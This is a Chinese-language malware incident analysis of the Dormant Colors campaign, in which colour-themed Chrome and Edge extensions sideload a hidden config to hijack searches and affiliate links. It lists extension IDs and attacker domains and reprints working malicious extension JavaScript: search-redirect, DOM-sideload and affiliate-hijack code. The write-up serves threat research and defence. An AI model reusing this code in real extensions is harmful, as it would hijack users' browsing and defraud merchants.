# [事件] Dormant Colors借视频与资源下载拦截页诱导点击安装超百万次高危浏览器扩展

* **攻击类型**：高危权限诱导 / 恶意广告拦截引导安装官方商店浏览器扩展（“休眠空壳”过审 + 安装后跳转页 DOM 暗渡陈仓侧载恶意配置，实施搜索劫持与电商返利劫持）
* **活跃时间与地区**：2022 年 10 月披露（Guardio Labs 于 2022-10-23 发布深度分析，Malwarebytes 同月跟进报道，该活动已持续运作一段时间并不断轮换域名与新变体） · 波及全球 Chrome 与 Microsoft Edge 桌面端用户，且存在利用个人受感染设备波及企业组织内网/云账号凭据的风险 · 定量指标：全球活跃安装量 **超过 100 万次（Over 1M / millions of active installations worldwide）**；至 2022 年 10 月中旬至少识别出 **30 余款** 扩展变体（Guardio IoC 清单列出 **35 个扩展 ID**，其中官方商店页面截图显示 `What Color` 在 Edge 商店拥有 9,000+ 用户、`more styles` 在 Chrome 商店拥有 5,000+ 用户）；隐藏注入的目标劫持域名列表多达 **10,993 个（10,000+）**。
* **涉事软件与样本**：
  * **伪装扩展名称（部分已披露变体）**：`Action Colors`、`Background Colors`、`Power Colors`、`more styles`、`Nino Colors`、`Change Color`、`More Styles`、`Dood Colors`、`Super Colors`、`refrech color`、`Mix Colors`、`imginfo`、`Mega Colors`、`WebPage Colors`、`Get colors`、`hex colors`、`what color`（Edge 商店标注作者 `Mark L. Montemayor`）、`soft view`、`Single Color`、`border colors`、`colors scale`、`colors mode`、`style flex`（源码称 `styleflex`，ID：`adpffjpbhgiofmjffgcnohaielbeekfk`）、`Xer Colors`。
  * **全部 35 个扩展 ID**：`edbgoocdeaamfeeeocpfkpfjmjnmhcla`、`egfchmabkmedeeempggjnolmijhfdagi`、`opkokhpmbgjdfjbggnmdnoekjknnaghh`、`hmaclblocpanindmnimojolnaclhfole`、`ehbjgclhokkohpolmaipdehahneepele`、`imkhfhibmmkbheampboljhbmjlhjdlmk`、`elemmnlneeddpnhlgkfhipecchjebcgk`、`mpdelknfnohhapohdlgfekdfkamkolok`、`ddbdapfmebdgkjkjgddapklpghceojmb`、`fjekbjmijhhpcdclgmejeadnpiepncbc`、`pbpddckmkaicajigbchfomigmmkkdoke`、`ekldkpcedenimoinejnfdpfaffpinhki`、`jlpahiloaaihfkckaaihjecoggkoeaca`、`adpffjpbhgiofmjffgcnohaielbeekfk`、`dbikcelahekbgkiljdppbimlhinomclc`、`kcfdboeljlefeagnjaheanpmhddpdced`、`fceoddkknbldnpigkpdgpldjbkgammgm`、`jjopiefdgbhpkohefjckmllpfjidbegj`、`gejnljpgdanbokhpfbkcfdhppbadhaik`、`dolkekeohjbdpclenociegcnolpipafo`、`offhdmdommnophkdkgciggcghoioimdo`、`amjpdgpgkinjeonoelcinmjdopohhgci`、`fjjcldfecppdliaaljdgjbjdcmkemidl`、`ajpffhafeldpnckpoemahieecnphaldi`、`mbfbhfipcpijkpehhkdceahlliegfchg`、`maembbfdjjclmehfclijpljfnpeoafgc`、`hbidbmehgcplinfedbdpegpinfphhjdj`、`mmnmjaaahajpohkgfdicddpoedkdidkp`、`bmhaidbpfbdgfgjbgphbmmbdejabldpp`、`gdemnenfidchpoijhfgfjmjljohbaajc`、`bppigngppakjooidhckpoboboboaghdj`、`fhpcjlokhfjadfcnhdhphhdlcafmpook`、`kanegamnjhfjdblagekgnffmjcfiphao`、`dpffejkpogfomgjgigpeccndfonkpiad`、`gkghknppcanelmfgeffbmfjpoklnnmbk`。
  * **C2、侧载与返利劫持域名**：`getcolor1.php`（侧载武器化页）、`isloov[.]com`、`changecolorss[.]com`、`simpledark-tab[.]com`、`toodipex-sucticago[.]icu`、`productivitytab[.]co`、`smashofferss[.]com`、`superofferss[.]com`、`smashsearches[.]com`、`smashaff[.]com`、`005gs[.]com`、`lkbx[.]me`、`websearches[.]club`、`nkingwithea[.]com`、`electricwheelss[.]com`，以及 `xcfss[.]xyz`、`pelsx[.]xyz`、`xcfss3[.]xyz`、`eisx2[.]xyz`、`lso2[.]xyz`、`eisx[.]xyz`、`vnhs[.]xyz`、`dgopx[.]xyz`、`yt5ds[.]xyz`、`eisx3[.]xyz`、`666xs[.]xyz`、`sikxsx[.]xyz`、`bvii[.]xyz`、`sokjs[.]xyz`、`cs5s[.]xyz`、`rssok[.]xyz`、`188xs[.]xyz`、`udjx[.]xyz`、`zcgxd[.]xyz`、`lso1[.]xyz`、`eisx4[.]xyz`、`xcfss2[.]xyz`。
  * **高危浏览器能力**：全站页面注入 `content.js` 读取任意网页 DOM（`window.addEventListener("load", ...)`）、`chrome.webNavigation.onBeforeNavigate` 全量浏览 URL 监听、`chrome.tabs.update` 强制篡改标签页地址与本地持久化存储（`chrome.storage.local`）。

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：视频流与文件下载前置拦截页诱骗（接触与引流）

* **行为序列与强迫交互**：
  1. 攻击者通过网页恶意广告（Malvertising）投放诱饵，当访客尝试观看在线视频流或下载广告提供的文件/电子书时，页面触发强制重定向。
  2. 浏览器跳转至一个虚假的前置拦截页，阻止用户直接播放视频或获取资源，强迫用户认为“必须先安装推荐的扩展程序”才能解锁后续访问。
* **真实诱骗原话 / 界面文案**：

> **【原文转述话术（恶意广告前置拦截页）】**
> * 当用户尝试观看视频流或下载广告资源时，重定向页面告知访客：**必须先下载并安装指定的浏览器扩展程序（they need to download an extension first）**，否则无法观看目标视频或下载目标电子书。

#### 阶段 2：导流官方扩展商店诱导安装无害“休眠”工具（诱导下载与授权）

* **行为序列与强迫交互**：
  1. 受害者为继续观看视频或完成下载点击确认后，页面直接将其导流至 Chrome Web Store 或 Microsoft Edge Add-ons 官方应用商店中的某一款“网页配色/样式调整”扩展页面（如 `What Color`、`more styles`、`style flex` 等）。
  2. 由于这些扩展在初始上传时处于“休眠状态（Dormant State）”，源码中充斥 `cssbgcolors()`、`setlightmodes()` 等看似无害的颜色/间距调节或 RGB 转换死代码，因此得以全部通过 Chrome 与 Edge 官方商店审核并公开发布。
  3. 受害者在官方商店页面点击“获取（Get）”或“添加至 Chrome（Add to Chrome）”完成安装，使扩展获得在所有访问网站注入 `content.js` 并监听、更新标签页的高危浏览器权限。
* **真实诱骗原话 / 界面文案**：

> **【官方商店伪装描述原话（`What Color` Edge Add-ons 商店截图）】**
> * `"apply different colors to webpage background and find which looks perfect"`（“为网页背景应用不同颜色并找到最完美的搭配”）

![阶段 2 实景（报告原图）：Dormant Colors 恶意扩展家族部分变体名称与图标清单](../../../assets/report_screenshots/p1_perm/guard-io-2c0a9b4e51_ae874d36.png)

![阶段 2 实景（报告原图）：Dormant Colors 扩展在 Microsoft Edge（What Color，9,000+ 用户）与 Chrome 网上应用店（more styles，5,000+ 用户）的上架安装界面](../../../assets/report_screenshots/p1_perm/guard-io-2c0a9b4e51_1378891b.png)

#### 阶段 3：安装后静默“感谢页”跳转链 DOM 暗渡陈仓侧载武器（武器化激活）

* **行为序列与强迫交互**：
  1. 扩展安装一经完成，立即自动关闭商店弹窗并新建标签页，将用户重定向至一个看似全黑空白的“感谢页（thank you page）”，紧接着再跳转至一个普通广告页（如 `https://nkingwithea[.]com/?tid=956865&subid=typage`），诱导用户顺手关闭该标签页而毫无察觉。
  2. 在此重定向链中间，页面加载 `getcolor1.php`（以 HTTP 200 返回约 200 KB 的重度混淆 HTML/JS 脚本，而非正常 HTTP 302 跳转）：脚本在不可见黑色背景中动态插入两个 HTML 元素——`id="colorstylecsse"` 的 `<h1>`（内含以 `#` 分隔的 19 组搜索劫持规则与正则）和 `id="colorrgbstylesre"` 的 `<h2>`（内含逗号分隔的 **10,993 个**目标域名列表），同时生成一个指向 `https://superofferss.com/r.php?payout=OPTIONAL&cnv_id=...` 的 `<img>` 标签回传安装追踪凭据，最后用 JS 执行 `document.location` 跳转到广告页掩护退场。
  3. 注入所有页面 DOM 的扩展脚本 `content.js` 借由 `window.addEventListener("load", ...)` 捕获到上述两个特定 ID 元素，将其 `innerText` 通过 `chrome.runtime.sendMessage`（消息键名分别为 `stylergb` 和 `color`）发送给后台 `background.js`。
  4. `background.js` 将接收到的规则字符串与域名表存入 `chrome.storage.local` 持久化，并用 `rgbpag()` 动态编译出正则对象，将原本“休眠”的空壳扩展瞬间激活为全功能劫持木马。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段诱骗文字（页面在视觉上刻意呈现全黑空白“感谢页”并迅速跳往常规广告，避免引起用户警觉）。

#### 阶段 4：全网搜索劫持、上万站点联盟返利劫持与远期钓鱼风险（窃密与收割）

* **行为序列与强迫交互**：
  1. **搜索引擎劫持（Search Hijacking）**：`background.js` 利用 `chrome.webNavigation.onBeforeNavigate` 持续监控全部浏览请求；一旦命中 Google、Yahoo、Bing、Ecosia、DuckDuckGo 或 Ask.com 的搜索 URL（且排除含 `&first` 的 Bing 相关搜索请求），立即提取搜索词参数 `p` 或 `q`，调用 `chrome.tabs.update()` 强行改写标签页地址跳转至 `https://005gs.com/bingchr?q=<关键词>`，借广告展示与出售搜索数据获利。
  2. **10,993 个目标站点联盟返利与成人广告劫持（Affiliation Hijacking）**：`colorcheck()` 函数逐站核对当前主机名是否命中 `boxm[]` 名单（涵盖 `365games.co.uk`、`alibaba.com`、`ebay.com`、`best.aliexpress.com`、`amazon.com`、`avast.com`、`ftx.us`、`bitfinex.com`、`etoro.com`、`bovada.lv` 等电商、软件、加密交易所、博彩与成人站）。命中后按节流定时器（一般网站间隔 **7,200 秒**，`amazon.com` 特殊设为 **86,400 秒**）通过 `chrome.tabs.update()` 将页面重路由至 `https://smashaff.com/redirect?&url=<目标域名>`：
     * **AliExpress**：跳转至联盟链接 `https://s.click.aliexpress.com/e/_AZEgcp` 后再返回商城首页，冒领推广佣金；
     * **Amazon**：先导流至电动自行车评测文章 `https://electricwheelss.com/2022/08/04/top-5-ancheer-electric-bikes-of-2021-reviews-pros-cons/`，再附带返利追踪跳回 Amazon 对应商品页；
     * **成人站点**：全部命中域名直接导向 `smashaff.com/adult`，再经 `smashofferss.com/r.php?key=oc88a3` 跳转至攻击者指定的广告着陆页。
  3. **可动态重配置的定向鱼叉钓鱼与木马投放能力**：Guardio 分析指出，攻击者随时可在服务端修改侧载规则与跳转配置，在用户访问 Facebook、Twitter、网银或企业云办公门户时，将其无缝劫持至高仿登录钓鱼页或恶意软件下载站，借受感染个人设备窃取企业员工账号凭据并渗透组织内网。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段额外界面诱骗话术（劫持通过后台静默重写浏览器标签页 URL 实现）。

---

### 真实样本静态逆向与代码对抗特征

1. **休眠期伪装函数与后续武器化监听器（`background.js`）**：
   * 扩展源码大量使用配色主题命名掩盖真实逻辑（如 `cssbgcolors()`、`setlightmodes()`、`rgbcu()`、`rgbpag()`）：
```javascript
function rgbcu(rgbh, rgbcolor) {
    var rgbi = "";
    if (rgbh.indexOf(rgb[0]) !== -1) {
        rgbi = rgbcolor.get("p"); // Yahoo 使用参数 p=
    } else {
        rgbi = rgbcolor.get("q"); // 其他搜索引擎使用参数 q=
    }
    return rgb[3] + rgbi; // 拼接为 "https://005gs.com/bingchr?q=" + 搜索词
}

chrome.webNavigation.onBeforeNavigate.addListener((rgbw) => {
    if (rgb != undefined) {
        if (styledefault.test(rgbw.url) || styley.test(rgbw.url) || styled.test(rgbw.url) || stylea.test(rgbw.url)) {
            rgbhs(rgbw.tabId, rgbw.url);
            rgbownl[rgbw.tabId] = 1;
            let rgbcu = rgbre(rgbw.url);
            if (rgbw.url.includes(rgb[11])) { // "&first"
                return false;
            }
            chrome.tabs.update(rgbw.tabId, { url: rgbcu });
        }
    }
});
```

2. **跳转页 DOM 侧载载荷结构（`getcolor1.php`）**：
   * 在全黑空白页（`background-color: #000000`）动态生成隐藏元素 `colorstylecsse`（`h1`）与 `colorrgbstylesre`（`h2`），前者写入 `#` 分隔的 19 项搜索劫持配置，后者写入 10,993 个目标域名：
```javascript
// colorstylecsse 注入的配置串明文（由 '#' 分割为 rgb[0..18]）
"yahoo.com#p#q#https://005gs.com/bingchr?q=#^http(s)?://(www|search?).(google|yahoo|bing|ecosia)?.[a-z]{2,4}/search#^http(s)?://(www|search?).yahoo.com/yhs/search#duckduckgo.com/?q=#ask.com/web?#/%20/g#+#www.#&first#bing.com#7fk8qechol#popup#https://smashaff.com/redirect?&url=#www#amazon.com#colort"
```
   * 同步通过 `<img>` 像素请求向 `https://superofferss.com/r.php?payout=OPTIONAL&cnv_id=...` 上报 `uclick` 追踪信息，并将 `document.location` 重定向至 `https://nkingwithea.com/?tid=956865&subid=typage`。

3. **`content.js` 跨上下文提取与 `background.js` 持久化激活**：
```javascript
// content.js：页面加载完成后扫描特定 ID 元素并回传至后台 Worker
window.addEventListener("load", function () {
    var stylecss = document.getElementById("colorstylecsse");
    if (stylecss != null) {
        chrome.runtime.sendMessage({ stylergb: stylecss.innerText });
    }
    var page = document.getElementById("colorrgbstylesre");
    if (page != null) {
        chrome.runtime.sendMessage({ color: page.innerText });
    }
});
```
```javascript
// background.js：持久化存储至 chrome.storage.local 并构建匹配正则
chrome.runtime.onMessage.addListener(function (e, f, p) {
    if (e.stylergb != null) {
        chrome.storage.local.set({ rgbcolors: e.stylergb });
        rgb = e.stylergb.split("#");
        rgbpag();
    }
});

function rgbpag() {
    styledefault = new RegExp(rgb[4]);
    styley = new RegExp(rgb[5]);
    styled = new RegExp(rgb[6]);
    stylea = new RegExp(rgb[7]);
}
```

4. **联盟返利劫持与节流控制逻辑（`colorcheck()`）**：
```javascript
function colorcheck(e, u, s) {
    var newpages = new URL(s.url);
    var colorh = newpages.host;
    if (colorh.includes(rgb[16])) { // "www"
        colorh = colorh.slice(4, colorh.length);
    }
    for (var i = 0; i <= boxm.length - 1; i++) {
        if (boxm[i].includes(colorh)) {
            chrome.storage.local.get(["colorcl"], function (colorst) {
                var obje = colorst.colorcl;
                if (parseInt(obje[Object.keys(obje)[i]]) < Math.round(Date.now() / 1000)) {
                    coloronc(i, 7200);
                    if (colorh.includes(rgb[17])) { // "amazon.com"
                        coloronc(i, 86400);
                    }
                    colo(s.id, rgb[15] + colorh); // chrome.tabs.update -> "https://smashaff.com/redirect?&url=" + colorh
                }
            });
            break;
        }
    }
}
```

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * [Guardio Labs: Dormant Colors Campaign With Over 1M Extensions Installed](https://guard.io/labs/dormant-colors-live-campaign-with-over-1m-data-stealing-extensions-installed)
  * [Malwarebytes: Dormant Colors Browser Hijackers Analysis](https://www.malwarebytes.com/blog/news/2022/10/report-popular-yet-harmful-browser-hijackers-could-be-used-for-more-nefarious-tasks)
